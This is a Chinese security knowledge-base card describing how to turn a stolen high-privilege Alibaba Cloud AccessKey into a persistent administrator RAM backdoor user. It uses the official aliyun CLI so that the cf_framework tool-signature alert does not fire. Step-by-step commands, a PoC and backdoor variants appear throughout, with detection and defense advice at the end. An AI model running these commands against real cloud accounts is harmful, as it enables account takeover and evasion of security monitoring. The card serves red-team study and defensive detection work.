---
id: cloud-cloud-iam-aliyun-ak-manual-ram-admin-backdoor-evade-alert
title: 阿里云高权限 AK 手工 aliyun CLI 创建 RAM 管理员后门用户：CreateUser + CreateLoginProfile + AttachPolicyToUser 并规避 CF 工具特征告警
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: aliyun-ak-manual-ram-admin-backdoor-evasion
tags:
- cloud
- aliyun
- cloud-iam
- ram
- persistence
- credential
- evasion
- alert-evasion
cve: []
severity: high
confidence: medium
created: '2026-12-11'
updated: '2026-12-11'
status: verified
verification:
  verified_by: V1063
  verified_at: '2026-12-11T04:39:04+08:00'
  notes: 已对照原文与图01-13核对：CF阶段告警两类（图08异常创建高权限子账户、图09 AK被黑客工具使用含cf_framework UA与AttachPolicyToUser），手工aliyun CLI三步CreateUser/CreateLoginProfile/AttachPolicyToUser后test用户可登录（图10-12），刷新仍只有CF阶段2条旧告警（图13）；图06证实2024-08-26起AdministratorAccess RAM用户强制MFA。与cloud-cloud-iam-aliyun-temp-credential-cf-console-takeover对比：同RAM后门原语但触发（长期root AK vs 元数据STS）、PoC（官方CLI手工三步 vs CF一条龙）与核心贡献（工具特征告警规避分析）均不同，--force append_scenario理由成立。卡内无AK/SK明文泄漏，affected_versions按云服务省略。
url: /docs/cloud/cloud-iam/cloud-cloud-iam-aliyun-ak-manual-ram-admin-backdoor-evade-alert/
draft: false
kb_aliases:
- 阿里云 AK 手工建后门用户
- aliyun ram CreateUser 后门
- 规避云安全中心告警
- 高权限子账户告警
- cf 工具告警规避
- RAM 管理员用户持久化
---

## 一句话结论

拿到阿里云高权限 AK/SK 后，直接使用 CF 等工具接管控制台会触发“检测到您的 AK 正在被黑客工具使用（UserAgent=cf_framework）”与“异常的创建高权限子账户行为”两类告警；改用官方 `aliyun` CLI 手工执行 `ram CreateUser` → `ram CreateLoginProfile` → `ram AttachPolicyToUser(AdministratorAccess)`，即可在作者测试环境中建立可登录控制台的管理员 RAM 后门用户且未产生新告警（规避效果依赖云安全中心策略与聚合窗口，非普遍保证）。

## 原理

- **AK/SK 即 API 身份**：阿里云 AccessKey 可直接调用 RAM OpenAPI；只要凭证具备 RAM 管理权限（如 `AdministratorAccess`），即可派生新的 RAM 用户，不需要账号密码或原主账号 MFA。
- **两类检测点**：
  1. **工具特征检测**：云安全中心识别 API 请求的 UserAgent/调用指纹。CF 工具的 Go HTTP 客户端上报 `cf_framework` 特征，调用 `AttachPolicyToUser` 等敏感 API 时告警“检测到您的 AK 正在被黑客工具使用”，告警详情直接列出 `调用UserAgent: AlibabaCloud (windows; amd64) Go...`、`黑客工具: cf_framework`。
  2. **行为检测**：“检测到您创建了管理员权限的子账户，并启用了 Web 控制台登录”，即 `CreateUser`+控制台登录配置+管理员策略绑定的组合行为，CF 的 `console` 接管默认创建 `crossfire` 用户时触发。
- **手工路径为何可能规避工具特征**：官方 `aliyun` CLI 的 UserAgent 是阿里云官方 CLI 标识，不含 `cf_framework` 等黑客工具特征，因此不落入工具签名类检测；文章实测手工创建后刷新云安全中心没有新增告警（仍只有 CF 阶段产生的 2 条旧告警）。
- **登录前提-MFA**：2024-08-26 起阿里云按 UID 逐步要求被授予 `AdministratorAccess` 的 RAM 用户登录时必须绑定 MFA（短信/虚拟 MFA/通行密钥），攻击者需在登录流程中完成 MFA 绑定（文章在自有环境完成手机短信验证）。
- **根因/边界**：检测依赖具体指纹与聚合策略而非权限模型本身——手工 CLI 只是去掉了黑客工具 UA，创建管理员子账户这一行为本身仍具备被行为检测命中的要素；作者单环境未告警不代表其他环境/时间窗口同样安全。

## 触发条件

- 已获得阿里云高权限 AK/SK（主账号 AK 或具备 RAM 管理权限的 RAM 用户 AK）。
- 攻击者可访问阿里云公网 API（`ram.aliyuncs.com`）与控制台登录页（`signin.aliyun.com`）。
- 账号未对该 AK 禁用 RAM 写操作、未对创建管理员子账户做实时阻断。
- 需能完成新 RAM 用户登录时的 MFA 绑定（虚拟 MFA 可自行绑定；短信方式需可控手机号）。

## 利用步骤

1. 安装并配置官方 CLI：下载 `aliyun-cli-linux-latest-amd64.tgz` 解压到 PATH，`aliyun configure` 填入 AK/SK 与 region。
2. 创建 RAM 用户：`aliyun ram CreateUser --UserName test`，记录响应中的 UserId/UserName。
3. 开启控制台登录：`aliyun ram CreateLoginProfile --UserName test --Password <密码>`。
4. 查询系统策略：`aliyun ram ListPolicies`，确认 `AdministratorAccess` 的 PolicyName（系统策略，PolicyType=System）。
5. 绑定管理员权限：`aliyun ram AttachPolicyToUser --PolicyType System --PolicyName AdministratorAccess --UserName test`。
6. 打开 `signin.aliyun.com`，以 RAM 用户名 + 密码登录，完成 MFA 绑定（短信/虚拟 MFA），进入控制台接管资产。
7. 对比审查：手工操作不会产生 CF 的 `cf_framework` UA 特征；创建管理员子账户的行为告警是否触发取决于目标云安全中心配置，需在授权环境评估。

## PoC

```bash
# 官方 CLI 配置
aliyun configure   # 填入 AccessKeyId / AccessKeySecret / region

# 创建后门 RAM 用户
aliyun ram CreateUser --UserName test

# 开启控制台登录并设置密码
aliyun ram CreateLoginProfile --UserName test --Password 'P@ssw0rd!'

# 查找系统策略名
aliyun ram ListPolicies

# 绑定管理员权限
aliyun ram AttachPolicyToUser --PolicyType System --PolicyName AdministratorAccess --UserName test
```

```text
CreateUser 响应：User.UserName=test，UserId=205221941091078631，CreateDate=2025-03-04T12:24:39Z
CreateLoginProfile：MFABindRequired=true
随后 signin.aliyun.com 用 test + 密码登录成功（控制台显示当前身份 test@<uid>.onaliyun.com，需完成 MFA 绑定）
```

## 变体与关联

- 变体：为后门用户再创建长期 AccessKey（`ram CreateAccessKey`），获得不依赖控制台的 API 后门；把新用户加入管理员用户组而非直接绑策略；使用 STS 临时凭证时同样适用。
- 变体：CF 工具的 `cf alibaba console` 走同一 RAM API，但携带 `cf_framework` UA 且默认用户名 `crossfire`，更易被工具特征与行为检测命中。
- 关联：[[cloud-cloud-iam-aliyun-temp-credential-cf-console-takeover]]（CF 工具版控制台接管与 crossfire 后门用户）；[[cloud-cloud-iam-tencent-cam-subuser-console-takeover]]（腾讯云 tccli 手工创建管理员子用户同型）；AWS/GCP 对应的后门用户持久化思路。
- 边界：文章为主账号 root AK 的自建环境演示，告警“规避”仅证明单次观察；生产目标可能因行为检测、IP 画像、告警聚合或 MFA 策略失败。

## 检测与防御

- 检测：审计 `ram:CreateUser`、`ram:CreateLoginProfile`、`ram:AttachPolicyToUser`（尤其绑定 AdministratorAccess）的调用来源 IP/UserAgent/时间；识别非官方 CLI/控制台 UA、单账号短时间内“建用户+开登录+绑管理员”组合；`signin.aliyun.com` 新 RAM 用户异地/新设备登录；对 `cf_framework`、`crossfire` 等已知工具特征告警。
- 防御：AK 最小权限并定期轮换、优先使用 STS 临时凭证；禁止业务/主账号 AK 具备 RAM 写权限；对 RAM 管理 API 启用 MFA/审批与实时阻断；开启云安全中心“异常创建高权限子账户”“AK 被黑客工具使用”等告警并接入处置；定期审计 RAM 用户、登录配置与策略绑定；为所有管理员用户强制 MFA。
